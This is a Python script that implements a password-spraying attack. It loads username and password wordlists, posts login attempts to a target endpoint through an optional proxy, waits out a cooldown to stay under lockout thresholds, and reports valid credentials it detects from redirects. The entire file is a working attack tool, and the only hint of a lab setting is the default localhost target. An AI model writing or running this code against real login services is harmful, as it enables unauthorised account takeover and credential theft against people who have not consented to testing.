import argparse
import re
import time
from pathlib import Path

import requests

BASE_DIR = Path(__file__).resolve().parent
DEFAULT_USERS = BASE_DIR / "users.txt"
DEFAULT_PASSWORDS = BASE_DIR / "passwords.txt"


def build_parser():
    parser = argparse.ArgumentParser(
        description="Password spraying utility with tunable cooldown."
    )
    parser.add_argument("--url", default="http://localhost/login.php", help="Target login endpoint.")
    parser.add_argument("--users", default=str(DEFAULT_USERS), help="Path to usernames list.")
    parser.add_argument("--passwords", default=str(DEFAULT_PASSWORDS), help="Path to passwords list.")
    parser.add_argument("--attempts", type=int, default=2, help="Number of passwords to try before sleeping.")
    parser.add_argument("--delay", type=float, default=5.0, help="Sleep duration in seconds once attempts are reached.")
    parser.add_argument(
        "--proxy",
        default="http://127.0.0.1:8080",
        help="HTTP proxy. Use 'none' to disable.",
    )
    parser.add_argument("--timeout", type=float, default=10.0, help="Request timeout in seconds.")
    return parser


def load_wordlist(path):
    with open(path, "r", encoding="utf-8") as handle:
        return [line.strip() for line in handle if line.strip()]


def password_spray(url, users, passwords, attempts, delay, proxy, timeout):
    proxies = {"http": proxy, "https": proxy} if proxy.lower() != "none" else None
    count = 0

    for password in passwords:
        if attempts > 0 and count >= attempts:
            time.sleep(delay)
            count = 0
        count += 1

        for user in users:
            payload = {"username": user, "password": password}
            try:
                response = requests.post(url, data=payload, proxies=proxies, timeout=timeout)
            except requests.RequestException as exc:
                print(f"[!] Error for {user}:{password} -> {exc}")
                continue

            if re.search(r"Invalid", response.text, re.IGNORECASE):
                print(f"Invalid: {user}:{password}")
                continue

            for step in response.history:
                if step.status_code in (301, 302, 303, 307, 308):
                    loc = step.headers.get("Location", "")
                    print(f"Valid : {user}:{password} -> Redirect to -> {loc}")
                    break
            else:
                print(f"Unable to determine login status for {user}:{password}")


def main():
    args = build_parser().parse_args()
    users = load_wordlist(args.users)
    passwords = load_wordlist(args.passwords)
    password_spray(
        args.url,
        users,
        passwords,
        args.attempts,
        args.delay,
        args.proxy,
        args.timeout,
    )


if __name__ == "__main__":
    main()
